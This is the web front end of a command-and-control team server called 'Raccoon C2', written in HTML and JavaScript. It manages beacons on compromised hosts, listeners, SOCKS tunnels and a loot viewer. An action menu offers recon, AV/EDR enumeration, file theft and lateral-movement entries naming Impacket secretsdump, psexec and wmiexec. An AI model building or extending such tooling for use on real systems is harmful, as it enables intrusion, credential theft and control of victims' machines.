<symbol id="i-minus" viewBox="0 0 24 24" stroke-width="1.8" stroke-linecap="round"><path d="M5.4 12h13.2"/></symbol>
<symbol id="i-fit" viewBox="0 0 24 24" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M4 9.2V4h5.2M14.8 4H20v5.2M20 14.8V20h-5.2M9.2 20H4v-5.2"/></symbol>
<symbol id="i-book" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M4.2 4.4h5.2A2.6 2.6 0 0 1 12 7v12.6a2 2 0 0 0-2-2H4.2z"/><path d="M19.8 4.4h-5.2A2.6 2.6 0 0 0 12 7v12.6a2 2 0 0 1 2-2h5.8z"/></symbol>
<symbol id="i-chart" viewBox="0 0 24 24" stroke-width="1.7" stroke-linecap="round"><path d="M3.8 20.2h16.4"/><path d="M7.4 20.2v-8.4M12 20.2V6.2M16.6 20.2v-5.4"/></symbol>
<symbol id="i-hourglass" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M6.8 3.6h10.4M6.8 20.4h10.4"/><path d="M8.2 3.6v3.2L12 11l3.8-4.2V3.6M8.2 20.4v-3.2L12 13l3.8 4.2v3.2"/></symbol>
<symbol id="i-eye" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M2.4 12S6 6 12 6s9.6 6 9.6 6-3.6 6-9.6 6-9.6-6-9.6-6z"/><circle cx="12" cy="12" r="2.8"/></symbol>
<symbol id="i-rec" viewBox="0 0 24 24"><circle cx="12" cy="12" r="5.6" fill="currentColor" stroke="none"/></symbol>
<symbol id="i-chevron" viewBox="0 0 24 24" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M9.4 5.4 16 12l-6.6 6.6"/></symbol>
<symbol id="i-external" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M13.6 4.4h6v6M19.6 4.4 10.4 13.6"/><path d="M18 14.6v4a1.6 1.6 0 0 1-1.6 1.6H5.6A1.6 1.6 0 0 1 4 18.6V7.8a1.6 1.6 0 0 1 1.6-1.6h4"/></symbol>
<symbol id="i-archive" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M4 7.8h16v12.4H4z"/><path d="M2.8 3.8h18.4v4H2.8z"/><path d="M10 12h4"/></symbol>
<symbol id="i-image" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.4 4.8h17.2v14.4H3.4z"/><circle cx="8.6" cy="10" r="1.8"/><path d="M3.4 16.8 9 11.8l3.8 3.6 3.2-2.6 4.6 4"/></symbol>
<symbol id="i-cert" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="9.4" r="5.4"/><path d="M8.8 14.1 7.6 21.2 12 18.6l4.4 2.6-1.2-7.1"/></symbol>
<symbol id="i-database" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><path d="M19.6 6.2c0 1.6-3.4 2.8-7.6 2.8S4.4 7.8 4.4 6.2 7.8 3.4 12 3.4s7.6 1.2 7.6 2.8z"/><path d="M4.4 6.2v11.6c0 1.6 3.4 2.8 7.6 2.8s7.6-1.2 7.6-2.8V6.2"/><path d="M4.4 12c0 1.6 3.4 2.8 7.6 2.8s7.6-1.2 7.6-2.8"/></symbol>
<symbol id="i-scissors" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="6.4" cy="6.4" r="2.6"/><circle cx="6.4" cy="17.6" r="2.6"/><path d="M8.6 8.2 20 19.6M20 4.4 8.6 15.8"/></symbol>
<symbol id="i-chat" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M20.4 15.2a1.8 1.8 0 0 1-1.8 1.8H8.2L4 20.6V5.4a1.8 1.8 0 0 1 1.8-1.8h12.8a1.8 1.8 0 0 1 1.8 1.8z"/><path d="M8.4 8.6h7.2M8.4 12h4.8"/></symbol>
<symbol id="i-cloud" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M7 18.4a4.4 4.4 0 0 1-.5-8.8 5.8 5.8 0 0 1 11.2 1.1 3.9 3.9 0 0 1-.7 7.7z"/></symbol>
<symbol id="i-mail" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.4 5.4h17.2v13.2H3.4z"/><path d="M3.4 6.4 12 13l8.6-6.6"/></symbol>
<symbol id="i-git" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="6.6" cy="6.2" r="2.6"/><circle cx="6.6" cy="18.2" r="2.6"/><circle cx="17.4" cy="9.4" r="2.6"/><path d="M6.6 8.8v6.8M17.4 12v1.2a3 3 0 0 1-3 3H9.4"/></symbol>
<symbol id="i-target" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="12" r="8.4"/><circle cx="12" cy="12" r="4.4"/><circle cx="12" cy="12" r="1"/></symbol>
<symbol id="i-link" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M10.2 13.8a3.6 3.6 0 0 0 5.1 0l3.1-3.1a3.6 3.6 0 0 0-5.1-5.1l-1.3 1.3"/><path d="M13.8 10.2a3.6 3.6 0 0 0-5.1 0l-3.1 3.1a3.6 3.6 0 0 0 5.1 5.1l1.3-1.3"/></symbol>
</svg>
<div id="app">
  <header>
    <img src="/logo.gif" alt="Trash Panda Paws"
         onerror="this.style.display='none'">
    <h1>RACCOON C2</h1>
    <span class="subtitle">Team Server</span>
    <div class="spacer"></div>
    <span class="status-dot"></span>
    <span class="info" id="server-info">Listening</span>
    <span id="tunnel-pill" class="lc-pills"></span>
    <span id="listener-pills" class="lc-pills"></span>
    <span id="listener-due" class="lc-pills"></span>
    <button class="topbar-ico-btn" onclick="showBeaconGen()" title="Beacon Generator"><svg class="ico" aria-hidden="true"><use href="#i-rocket"></use></svg></button>
    <button class="topbar-ico-btn" onclick="showListenerConsole()" title="Listeners"><svg class="ico" aria-hidden="true"><use href="#i-antenna"></use></svg></button>
    <button class="topbar-ico-btn" onclick="showTunnelConsole()" title="Tunnel"><svg class="ico" aria-hidden="true"><use href="#i-plug"></use></svg></button>
    <button class="topbar-ico-btn" onclick="showOperatorShell()" title="Operator Shell"><span class="opshell-glyph">&gt;<span class="opshell-cursor">_</span></span></button>
    <button class="topbar-ico-btn" onclick="showLootViewer()" title="Loot"><svg class="ico" aria-hidden="true"><use href="#i-gem"></use></svg></button>
    <button class="topbar-ico-btn" onclick="showServerLog()" title="Server Log"><svg class="ico" aria-hidden="true"><use href="#i-log"></use></svg></button>
    <div class="bell-wrap">
      <button class="bell-btn" onclick="toggleNotifPanel()" title="Notifications"><svg class="ico" aria-hidden="true"><use href="#i-bell"></use></svg><span class="bell-badge" id="bell-badge"></span></button>
      <div class="notif-panel" id="notif-panel">
        <div class="notif-header">
          <span>Notifications</span>
          <button onclick="clearNotifs()">Clear all</button>
        </div>
        <div class="notif-list" id="notif-list">
          <div class="notif-empty">No notifications yet</div>
        </div>
      </div>
    </div>
    <div class="gear-wrap">
      <button class="gear-btn" onclick="toggleSettings()" title="Server Settings"><svg class="ico" aria-hidden="true"><use href="#i-gear"></use></svg></button>
      <div class="settings-panel" id="settings-panel">
        <div class="settings-header">
          <span><svg class="ico" aria-hidden="true"><use href="#i-gear"></use></svg> Server Configuration</span>
          <button title="Close" onclick="toggleSettings()"><svg class="ico" aria-hidden="true"><use href="#i-close"></use></svg></button>
        </div>
        <div class="settings-body" id="settings-body">
          <div style="padding:20px;text-align:center;color:var(--text2)">Loading...</div>
        </div>
      </div>
    </div>
  </header>
  <div class="main">
    <div class="sidebar">
      <h2>Agents</h2>
      <div class="agent-list" id="agent-list"></div>
    </div>
    <div class="content" id="content">
      <div class="empty"></div>
    </div>
    <!-- The listener console. A sibling of #content and not a child:
         renderAgentView assigns #content.innerHTML wholesale on every
         agent click, and #content is an empty div until an agent is
         selected -- so a console in there would be wiped by selecting an
         agent and absent before the first one, which is exactly when an
         operator needs to create a listener. The operator shell met this
         first and solved it the same way. -->
    <div id="listener-view" class="lc-view" hidden>
      <div class="lc-head">
        <div class="lc-switch">
          <button type="button" class="lc-tab" onclick="hideListenerConsole()">Terminal</button>
          <button type="button" class="lc-tab on" aria-pressed="true">Listeners</button>
        </div>
        <span class="lc-count" id="lc-count"></span>
        <span class="lc-grow"></span>
        <span class="lc-auto" id="lc-auto"></span>
      </div>
      <div class="lc-tools">
        <button type="button" class="lc-primary" onclick="showListenerNew()"><svg class="ico" aria-hidden="true"><use href="#i-plus"></use></svg> New listener</button>
        <button type="button" onclick="listenerAction('start')">Start</button>
        <button type="button" onclick="listenerAction('stop')">Stop</button>
        <button type="button" onclick="listenerRestart()">Restart</button>
        <button type="button" onclick="listenerPayload()">Payload&hellip;</button>
        <button type="button" onclick="listenerRemove()">Remove</button>
      </div>
      <div class="lc-table-wrap">
        <table class="lc-table">
          <thead><tr>
            <th data-lc-sort="name">Name</th>
            <th data-lc-sort="transport">Transport</th>
            <th data-lc-sort="bind">Bind</th>
            <th data-lc-sort="health">Health</th>
            <th data-lc-sort="state">State</th>
            <th data-lc-sort="uptime">Uptime</th>
            <th>Counters</th>
            <th data-lc-sort="origin">Origin</th>
          </tr></thead>
          <tbody id="lc-rows"></tbody>
        </table>
      </div>
      <div class="lc-detail" id="lc-detail"></div>
    </div>
    <!-- The tunnel console, beside the listeners' and for the same
         reason: a sibling of #content, because renderAgentView rewrites
         that element on every agent click and it is empty until an agent
         is selected. The tunnel panel is read exactly then -- an
         endpoint started from a systemd unit has no fleet agent above it
         and no agent to click, and that is a supported deployment. -->
    <div id="tunnel-view" class="lc-view" hidden>
      <div class="lc-head">
        <div class="lc-switch">
          <button type="button" class="lc-tab" onclick="hideTunnelConsole()">Terminal</button>
          <button type="button" class="lc-tab on" aria-pressed="true">Tunnel</button>
        </div>
        <span class="lc-count" id="tc-count"></span>
        <span class="lc-grow"></span>
        <span class="lc-auto" id="tc-auto"></span>
      </div>
      <div class="tc-strip" id="tc-server"></div>
      <div class="lc-tools">
        <button type="button" class="lc-primary" onclick="showTunnelNew()"><svg class="ico" aria-hidden="true"><use href="#i-plus"></use></svg> New tunnel server</button>
        <button type="button" onclick="tunnelAction('start')">Start</button>
        <button type="button" onclick="tunnelAction('stop')">Stop</button>
        <button type="button" onclick="tunnelRemove()">Remove</button>
        <button type="button" onclick="tunnelEndpointAction('start')">Start endpoint</button>
        <button type="button" onclick="tunnelEndpointAction('stop')">Stop endpoint</button>
      </div>
      <div class="lc-table-wrap">
        <table class="lc-table">
          <thead><tr>
            <th data-tc-sort="identity">Endpoint</th>
            <th data-tc-sort="state">State</th>
            <th data-tc-sort="host">Host</th>
            <th data-tc-sort="port">SOCKS</th>
            <th data-tc-sort="shell">Shell</th>
            <th>Traffic</th>
            <th data-tc-sort="sessions">Sessions</th>
            <th data-tc-sort="agent">Fleet</th>
          </tr></thead>
          <tbody id="tc-rows"></tbody>
        </table>
      </div>
      <!-- The selected endpoint's card, unchanged from the overlay this
           replaced. It holds the SOCKS credential, the shell password
           and three attach commands, which is why it is a card and not
           a wider row: a table cell cannot hold a command an operator
           clicks to select. -->
      <div class="tc-detail" id="tc-detail"></div>
    </div>
  </div>
</div>
<div class="toast-container" id="toast-container"></div>
<div id="token-gate">
  <div class="tg-box">
    <h2><svg class="ico" aria-hidden="true"><use href="#i-lock"></use></svg> Operator token</h2>
    <p>The server's startup banner names the file it is in, on the <code>Token:</code> line. Kept in this tab only, and sent as a header, never in a URL.</p>
    <div id="tg-error">That token was rejected. Enter it again.</div>
    <input id="tg-input" type="password" aria-label="Operator token" autocomplete="off" spellcheck="false" placeholder="operator token"
      onkeydown="if(event.key==='Enter') submitToken()">
    <button type="button" onclick="submitToken()">Unlock</button>
  </div>
</div>
<div class="srvlog-drawer" id="srvlog-drawer">
  <div class="srvlog-header">
    <span><svg class="ico" aria-hidden="true"><use href="#i-log"></use></svg> Server Log</span>
    <button title="Close" onclick="closeSrvLog()"><svg class="ico" aria-hidden="true"><use href="#i-close"></use></svg></button>
  </div>
  <div class="srvlog-controls" id="srvlog-controls"></div>
  <div class="srvlog-body" id="srvlog-body"></div>
</div>

<script>
const TOKEN_KEY = "raccoon_token";
let selectedAgent = null;
let pollTimer = null;
let cmdHistory = [];
let cmdIdx = -1;
let knownAgents = {};
let lastHistLen = {};
let notifLog = [];
let unreadCount = 0;

function toast(type, title, msg, duration){
  const c = document.getElementById("toast-container");
  if(c){
    const el = document.createElement("div");
    el.className = "toast t-"+type;
    const icons = {success:ico("check"),warning:ico("warn"),error:ico("x-circle"),info:ico("bell")};
    el.innerHTML = '<span class="t-icon">'+(icons[type]||icons.info)+'</span>'
      +'<div class="t-body"><div class="t-title">'+title+'</div>'
      +'<div class="t-msg">'+msg+'</div></div>';
    // Appended, not written into the template above: `title` and `msg`
    // reach that template through innerHTML, and a control a message
    // could reason about is a control a message could forge. Six agents
    // checking in is six toasts, and five seconds each is right for one
    // of them and wrong for the stack, which sits where the header's own
    // menus and the bell are.
    const away = document.createElement("button");
    away.type = "button";
    away.className = "t-x";
    away.title = "Dismiss this notice";
    away.setAttribute("aria-label", "Dismiss this notice");
    away.textContent = "\u2715";
    const fade = () => { el.classList.add("fade-out");
                         setTimeout(() => el.remove(), 300); };
    const timer = setTimeout(fade, duration||5000);
    away.addEventListener("click", () => { clearTimeout(timer); fade(); });
    el.appendChild(away);
    c.appendChild(el);
  }
  notifLog.unshift({type, title, msg, time:new Date()});
  if(notifLog.length>50) notifLog.length=50;
  unreadCount++;
  updateBellBadge();
  renderNotifList();
}

function updateBellBadge(){
  const b = document.getElementById("bell-badge");
  if(!b) return;
  b.textContent = unreadCount>0 ? (unreadCount>99?"99+":unreadCount) : "";
  b.setAttribute("data-count", unreadCount);
}

function toggleNotifPanel(){
  const p = document.getElementById("notif-panel");
  if(!p) return;
  const opening = !p.classList.contains("open");
  p.classList.toggle("open");
  if(opening){ unreadCount=0; updateBellBadge(); renderNotifList(); }
}

function clearNotifs(){
  notifLog = [];
  unreadCount = 0;
  updateBellBadge();
  renderNotifList();
}

function renderNotifList(){
  const list = document.getElementById("notif-list");
  if(!list) return;
  if(!notifLog.length){ list.innerHTML='<div class="notif-empty">No notifications yet</div>'; return; }
  list.innerHTML = "";
  const icons = {success:ico("check"),warning:ico("warn"),error:ico("x-circle"),info:ico("bell")};
  notifLog.forEach((n,i) => {
    const el = document.createElement("div");
    el.className = "notif-item t-"+n.type+(i<unreadCount?" unread":"");
    const ago = timeSince(n.time.toISOString());
    el.innerHTML = '<span class="ni-icon">'+(icons[n.type]||icons.info)+'</span>'
      +'<div class="ni-body"><div class="ni-title">'+n.title+'</div>'
      +'<div class="ni-msg">'+n.msg+'</div></div>'
      +'<span class="ni-time">'+ago+'</span>';
    list.appendChild(el);
  });
}

document.addEventListener("click", e => {
  const panel = document.getElementById("notif-panel");
  const wrap = e.target.closest(".bell-wrap");
  if(panel && panel.classList.contains("open") && !wrap) panel.classList.remove("open");
});

// The operator token lives only in this tab's sessionStorage: the page is
// served without it, and it is sent as a header, never put in a URL.
function storedToken(){
  return sessionStorage.getItem(TOKEN_KEY) || "";
}

function H(){
  return {"Authorization":"Bearer "+storedToken(),"Content-Type":"application/json"};
}

function askForToken(rejected){
  const gate = document.getElementById("token-gate");
  // Only ever shown, never hidden here: a poll that finds no token must not
  // wipe the notice that the last one was rejected.
  if(rejected) document.getElementById("tg-error").style.display = "block";
  if(gate.classList.contains("open")) return;
  gate.classList.add("open");
  document.getElementById("tg-input").focus();
}

function submitToken(){
  const value = document.getElementById("tg-input").value.trim();
  if(!value) return;
  sessionStorage.setItem(TOKEN_KEY, value);
  location.reload();
}

// A rejected token is dropped, not retried: kept, it would survive a reload
// and every poll would fail silently against it.
function tokenRejected(){
  sessionStorage.removeItem(TOKEN_KEY);
  askForToken(true);
}

async function api(path, opts){
  if(!storedToken()){ askForToken(false); throw new Error("no operator token"); }
  const r = await fetch(path, {headers:H(), ...opts});
  if(r.status === 401){ tokenRejected(); throw new Error("operator token rejected"); }
  return r.json();
}

async function refreshAgents(){
  if(!storedToken()) return;
  const agents = await api("/api/agents");
  const list = document.getElementById("agent-list");
  list.innerHTML = "";
  agents.sort((a,b) => {
    const order = {online:0,stale:1,offline:2};
    return (order[a.status]||9) - (order[b.status]||9);
  });

  const currentIds = {};
  agents.forEach(a => {
    currentIds[a.agent_id] = a;
    const prev = knownAgents[a.agent_id];
    if(!prev){
      toast("success", "Agent Connected", esc(a.agent_id)+"<br>"+esc((a.user||"?")+"@"+(a.hostname||"?"))+" &middot; "+esc(a.os||"?"), 8000);
    } else if(prev.status!=="offline" && a.status==="offline"){
      toast("warning", "Agent Offline", esc(a.agent_id)+" went offline", 6000);
    } else if(prev.status==="offline" && a.status==="online"){
      toast("success", "Agent Back Online", esc(a.agent_id)+" reconnected", 5000);
    }
    knownAgents[a.agent_id] = {status:a.status};
  });

  agents.forEach(a => {
    const card = document.createElement("div");
    card.className = "agent-card" + (selectedAgent===a.agent_id?" active":"");
    card.onclick = () => selectAgent(a.agent_id);
    card.innerHTML = `
      <div class="name"><span class="dot ${a.status}"></span>${esc(a.agent_id)}</div>
      <div class="meta">${esc(a.user||'?')}@${esc(a.hostname||'?')} &middot; ${esc(a.os||'?')}</div>
      <div class="meta">${esc(a.arch||'')} &middot; last: ${timeSince(a.last_seen)}</div>
      <div class="meta">${agentDueLabel(a)}</div>
    `;
    list.appendChild(card);
  });
  document.getElementById("server-info").textContent = agents.length+" agent"+(agents.length!==1?"s":"");
  // The selected agent's profile chip, from the record this poll already
  // received. A pushed profile reaches the agent record only when the
  // beacon reports it back at its next check-in, and the header is drawn
  // once at selection -- so without this the chip said `No C2 Profile`
  // until the operator deselected the agent and selected it again.
  if(selectedAgent && currentIds[selectedAgent]){
    agentDrawHeader(currentIds[selectedAgent]);
  }
  // The fleet, for the header's countdown. Kept rather than re-fetched:
  // this list is already polled every three seconds and the countdown
  // ticks locally between them.
  listenerAgentsCache = agents;
  listenerDrawCountdown();
}

function agentDueLabel(agent){
  // Each agent's own next check-in, beside its last one. The header shows
  // the soonest across the fleet; this is the one an operator is looking
  // at when they wonder whether to wait.
  const due = nextCheckIn([agent], Date.now());
  if(!due) return "";
  if(due.overdue) return "due: overdue";
  return "due in " + Math.floor(due.seconds / 60) + ":"
    + String(due.seconds % 60).padStart(2, "0");
}

async function checkTaskResults(){
  if(!storedToken()) return;
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const prevLen = lastHistLen[selectedAgent]||0;
  if(hist.length>prevLen){
    for(let i=prevLen;i<hist.length;i++){
      const h = hist[i];
      if(h.status==="error"||h.status==="fail"){
        toast("error", "Task Failed", esc(h.cmd+(h.args?" "+h.args:""))+"<br>"+esc((h.output||"").substring(0,80)), 6000);
      }
    }
  }
  lastHistLen[selectedAgent] = hist.length;
}

function selectAgent(id){
  if(selectedAgent === id){
    selectedAgent = null;
    if(pollTimer){ clearInterval(pollTimer); pollTimer=null; }
    // The strip is gone with `#content`, so the tick has nothing to
    // write into and no agent to write about.
    agentUptimeBase = null;
    document.getElementById("content").innerHTML = '<div class="empty"></div>';
    refreshAgents();
    return;
  }
  selectedAgent = id;
  if(pollTimer) clearInterval(pollTimer);
  renderAgentView(id);
  pollTimer = setInterval(() => pollHistory(id), 2000);
  refreshAgents();
}

function agentUptimeTag(seconds){
  // The uptime element, spelled once. Two callers want it: the strip's
  // builder, from a record, and the one-second tick, from its base --
  // and before this existed they spelled the same element with the same
  // classes in two places, which is two places to get the class wrong.
  return '<span class="detail" id="agent-uptime">up '
    + formatUptime(Math.max(0, Math.round(Number(seconds) || 0)))
    + '</span>';
}

function agentHeaderFacts(info){
  // Every fact in the agent header that can change while the agent is on
  // screen, each as one complete element with its own id. One builder, so
  // `renderAgentView` and the poll's drawer cannot disagree about what a
  // record means.
  //
  // **Every element is always rendered.** An absent fact carries `hidden`
  // rather than being left out: the drawer then only ever swaps an
  // element's content, and never has to work out where in the strip to
  // insert one it cannot find -- which needs an anchor and is a whole
  // class of bug for seven spans' worth of nothing.
  //
  // The detail line is two elements on purpose. `user@hostname / PID` is
  // a line people copy out of and almost never changes; the uptime
  // changes every second. One element for both would retouch the
  // copyable half once a second and drop the selection with it.
  const stuck = info && info.stuck;
  return {
    arch: '<span class="tag" id="agent-arch">'
      + esc(info.arch || '?') + '</span>',
    os: '<span class="tag" id="agent-os">'
      + esc(info.os || '?') + '</span>',
    detail: '<span class="detail" id="agent-detail">'
      + esc(info.user || '?') + '@' + esc(info.hostname || '?')
      + ' \u00b7 PID ' + esc(info.pid || '?') + '</span>',
    uptime: agentUptimeTag(info.uptime),
    proxy: info.proxy_active
      ? '<span class="tag" id="agent-proxy" style="background:#1a6e1a">'
        + 'PROXY: ' + esc(info.proxy_active) + '</span>'
      : '<span class="tag" id="agent-proxy" hidden></span>',
    // The one tag whose title is the whole point: a task on this agent
    // runs with no outcome shown, which is not a fault anybody can read
    // off the word "DNS".
    dns: info.last_channel === 'dns'
      ? '<span class="tag" id="agent-dns" style="background:#6e5a1a"'
        + ' title="The last contact from this agent came over DNS. A task'
        + ' is delivered once and its result is never reported, so queue'
        + ' one here and it will run with no outcome shown. The one thing'
        + ' this agent can still tell you is why it is stuck -- see Stuck'
        + ' below, if it has said.">VIA DNS</span>'
      : '<span class="tag" id="agent-dns" hidden></span>',
    // The page's only account of why a beacon cannot get out, and the
    // most stale thing in this strip before the drawer existed: a rescue
    // that arrived after selection could not appear at all.
    stuck: stuck
      ? '<div class="ai-warns" id="agent-stuck" style="margin-top:6px">'
        + '<b>Stuck:</b> ' + esc(stuck.summary)
        + (stuck.dns_answered ? ''
           : ' <i>(the resolver did not answer, so nothing can leave)</i>')
        + '</div>'
      : '<div class="ai-warns" id="agent-stuck" hidden></div>',
  };
}

// What the uptime is counted from: the value the selected agent's beacon
// reported, the moment this browser received it, and whether that agent
// was still checking in. Null when no agent is selected.
//
// `uptime` does not advance between check-ins -- it is a number the
// beacon sends -- so a poll-only refresh would freeze it for a whole
// interval and then leap. For the shipped 300 seconds that is five
// minutes of `up 2m` followed by `up 7m`.
let agentUptimeBase = null;

function agentTickUptime(){
  // One second's worth of uptime, written into one element.
  //
  // An agent that has stopped checking in stops accruing: the poll keeps
  // delivering its last record, and counting on from it would claim
  // uptime this page cannot vouch for -- the beacon may have died a
  // minute after it last spoke. So the number stops where the beacon
  // left it and the fleet list's own status is what says why.
  const base = agentUptimeBase;
  if(!base) return;
  const el = document.getElementById("agent-uptime");
  if(!el) return;
  const elapsed = base.online
    ? Math.max(0, Math.round((Date.now() - base.at) / 1000))
    : 0;
  const drawn = agentUptimeTag(base.reported + elapsed);
  if(el.outerHTML !== drawn) el.outerHTML = drawn;
}

function agentDrawHeader(info){
  // The facts, written in place. Not `renderAgentView`, which assigns
  // `#content.innerHTML`: on a three-second poll that would take the
  // terminal's scroll position, any open side panel and whatever was
  // typed into it -- and `static/agent.js` mounts into
  // `#content .toolbar` by `parentNode ===` identity, so it would lose
  // its mount twice a minute.
  //
  // Each element is compared before it is written, so a poll that
  // changed nothing touches nothing: an operator copying `user@hostname`
  // out of the detail line keeps their selection through every tick that
  // tells them nothing new.
  const facts = agentHeaderFacts(info);
  for(const key of Object.keys(facts)){
    const el = document.getElementById("agent-" + key);
    if(!el) continue;
    if(el.outerHTML !== facts[key]) el.outerHTML = facts[key];
  }
  agentDrawProfileTag(info);
  // The tick's starting point, reset on every record: counting on from a
  // value the beacon has since corrected would drift by however long the
  // old base had been accruing.
  agentUptimeBase = {
    agent: selectedAgent,
    reported: Math.max(0, Math.round(Number(info.uptime) || 0)),
    at: Date.now(),
    online: info.status === "online",
  };
}

function agentProfileTag(info){
  // Whether a malleable C2 profile is live on this agent, and the way
  // into the dialog that changes it. **Both states are controls.** The
  // one with a profile always was; the one without carried no cursor and
  // no handler, so the state in which an operator most wants that dialog
  // -- there is none yet, and they are about to push one -- was the
  // state where clicking did nothing.
  //
  // Nothing out of `c2_profile` is printed. The agent record learns that
  // object from the beacon's own payload, so every field in it is
  // written by the far end; `active` is read as a boolean and no value
  // from it reaches the page.
  const on = !!(info && info.c2_profile && info.c2_profile.active);
  return on
    ? '<span class="tag" id="c2-profile-tag" style="background:#4a1a6e;cursor:pointer"'
      + ' onclick="showBeaconConfig()" title="A malleable C2 profile is'
      + ' live on this agent. Click for its details.">'
      + ico('shield') + ' C2 Profile</span>'
    : '<span class="tag" id="c2-profile-tag" style="background:#333;opacity:0.5;cursor:pointer"'
      + ' onclick="showBeaconConfig()" title="No malleable C2 profile on'
      + ' this agent, so it uses default random evasion headers. Click to'
      + ' open the beacon config, where one is pushed.">'
      + 'No C2 Profile</span>';
}

function agentDrawProfileTag(info){
  // The chip alone, replaced in place. Not `renderAgentView`, which
  // writes `#content.innerHTML` wholesale: on a three-second poll that
  // would take the terminal's scroll position, any open side panel and
  // whatever was typed into it -- and `static/agent.js` mounts into
  // `#content .toolbar` by `parentNode ===` identity, so it would lose
  // its mount twice a minute.
  const tag = document.getElementById("c2-profile-tag");
  if(!tag) return;
  const drawn = agentProfileTag(info);
  // Compared before writing, so text selection in the header survives
  // the ninety-nine ticks out of a hundred that change nothing.
  if(tag.outerHTML !== drawn) tag.outerHTML = drawn;
}

async function renderAgentView(id){
  const info = await api("/api/agents/"+id);
  const hist = await api("/api/agents/"+id+"/history");
  const content = document.getElementById("content");
  // Once, not once per fact: the builder is cheap but calling it seven
  // times in one template reads as though the facts came from seven
  // places.
  const facts = agentHeaderFacts(info);
  content.innerHTML = `
    <div class="agent-header">
      <span class="agent-name">${esc(id)}</span>
      ${facts.arch}
      ${facts.os}
      ${facts.detail}
      ${facts.uptime}
      ${facts.proxy}
      ${facts.dns}
      ${facts.stuck}
      ${agentProfileTag(info)}
    </div>
    <div class="terminal-wrap">
      <div class="toolbar">${actGroupBar()}</div>
      <div class="terminal-split">
        <div class="terminal-left">
          <div class="terminal" id="terminal"></div>
        </div>
        <div class="resizer" id="resizer"></div>
        <div class="side-panel" id="side-panel">
          <div class="side-panel-header">
            <span class="title" id="panel-title">Panel</span>
            <button title="Close this panel" onclick="closePanel()">${ico('close')}</button>
          </div>
          <div class="side-panel-body" id="panel-body"></div>
        </div>
      </div>
      <div class="input-bar">
        <span class="prompt">${esc(id)} &#10095;</span>
        <div style="flex:1;position:relative">
          <span class="ghost" id="ac-ghost"></span>
          <input id="cmd-input" placeholder="Type a command... (Tab to complete)" autocomplete="off" style="width:100%;position:relative;z-index:1">
          <div class="ac-dropdown" id="ac-dropdown"></div>
        </div>
        <button onclick="sendCmd()">Send</button>
      </div>
    </div>
  `;
  const term = document.getElementById("terminal");
  term.innerHTML = '<div class="t-system">Session opened with '+esc(id)+'</div>';
  hist.forEach(h => renderHistoryEntry(h));
  term.scrollTop = term.scrollHeight;

  const input = document.getElementById("cmd-input");
  input.addEventListener("keydown", handleInputKey);
  input.addEventListener("input", updateAutocomplete);
  input.focus();
}

// ── Agent actions ──
// The sixteen things that can be done to the selected host. Until
// 2026-12-01 they were sixteen flat buttons in one wrapping row, which at
// 1440px took two lines and left the agent layer's own button --
// appended by static/agent.js with margin-left:auto -- wherever the wrap
// happened to end. Each one said what it was called and never what it
// did, and none had a keyboard route.
//
// Four groups now, each an absolute menu under its button. Every entry
// carries a subtitle and an Alt-chord. `do` is the inline handler,
// written out rather than dispatched by name, so a grep for a function
// finds its call site and a dead entry is a dead grep.
const ACT_GROUPS = [
  {key: "files", label: "Files", icon: "folder", items: [
    {icon: "folder-open", label: "Browse host", key: "f",
     sub: "Walk the filesystem, download, send to loot",
     act: "actClose();openFileBrowser()"},
    {icon: "upload", label: "Upload a file", key: "u",
     sub: "Push a file from this machine onto the host",
     act: "actClose();triggerUpload()"},
    {icon: "download", label: "Download a path", key: "d",
     sub: "Pull a file off the host by its path",
     act: "actClose();promptDownload()"},
  ]},
  {key: "recon", label: "Recon", icon: "radar", items: [
    {icon: "user", label: "whoami", key: "w",
     sub: "The user the beacon process runs as",
     act: "actClose();quickCmd('shell','whoami','whoami')"},
    {icon: "key", label: "id", key: "i",
     sub: "Groups and privileges behind that user",
     act: "actClose();quickCmd('shell','id','id')"},
    {icon: "cpu", label: "sysinfo", key: "s",
     sub: "Kernel, architecture and release",
     act: "actClose();quickCmd('shell','uname -a','sysinfo')"},
    {icon: "list", label: "Processes", key: "p",
     sub: "The process list, security tooling flagged",
     act: "actClose();showProcs()"},
    {icon: "shield", label: "AV / EDR", key: "e",
     sub: "Which endpoint defences are present",
     act: "actClose();runAvEnum()"},
    {icon: "globe", label: "Netstat", key: "n",
     sub: "Connections and listening ports, assessed",
     act: "actClose();showNetstat()"},
  ]},
  {key: "lateral", label: "Lateral", icon: "nodes", items: [
    {icon: "nodes", label: "Pivot map", key: "m",
     sub: "Beacons, routes and discovered hosts as a graph",
     act: "actClose();showPivotMap()"},
    // The anchor is handed over deliberately. showImpacketMenu positions
    // its menu inside btn.parentElement and sets that element's
    // `position`, so passing an entry of this menu would overwrite the
    // group menu's own absolute placement -- and the group menu is gone
    // by then anyway. The toolbar button is where that menu has always
    // opened.
    {icon: "swords", label: "Impacket", key: "k",
     sub: "secretsdump, psexec, wmiexec and the rest",
     act: "showImpacketMenu(actClose('lateral'))"},
    {icon: "display", label: "RDP / VNC", key: "r",
     sub: "Open a desktop session on a discovered host",
     act: "actClose();showRdpDialog()"},
  ]},
